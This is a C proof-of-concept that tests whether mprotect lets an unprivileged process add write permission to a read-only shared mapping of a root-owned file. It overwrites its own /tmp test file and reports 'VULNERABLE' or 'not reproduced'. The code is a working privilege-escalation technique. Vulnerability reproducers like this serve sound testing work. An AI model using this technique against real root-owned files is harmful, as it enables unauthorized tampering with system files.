/* unprivileged user writes a root-owned 0644 file through mprotect */
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/wait.h>
int main(void){
  int fd=open("/tmp/victim",O_CREAT|O_TRUNC|O_WRONLY,0644); write(fd,"root-owned-original\n",20); close(fd);
  pid_t c=fork();
  if(!c){
    if(setgid(1000)||setuid(1000)){perror("setuid");_exit(1);}
    int r=open("/tmp/victim",O_RDWR); printf("mprotect-poc: open O_RDWR as uid %d: %s\n",getuid(), r<0?"denied (good)":"ALLOWED?");
    fd=open("/tmp/victim",O_RDONLY);
    char *p=mmap(0,4096,PROT_READ,MAP_SHARED,fd,0);
    if(p==MAP_FAILED){perror("mmap");_exit(1);}
    int m=mprotect(p,4096,PROT_READ|PROT_WRITE);
    printf("mprotect-poc: mprotect RW on read-only shared map: %d\n",m);
    if(m==0){memcpy(p,"PWNED-by-uid-1000!!",19); munmap(p,4096);}
    _exit(0);
  }
  waitpid(c,0,0);
  char b[64]={0}; fd=open("/tmp/victim",O_RDONLY); read(fd,b,63);
  printf("mprotect-poc: file now: %s", b);
  printf("mprotect-poc: %s\n", strncmp(b,"PWNED",5)==0?"VULNERABLE":"not reproduced");
  return 0;
}
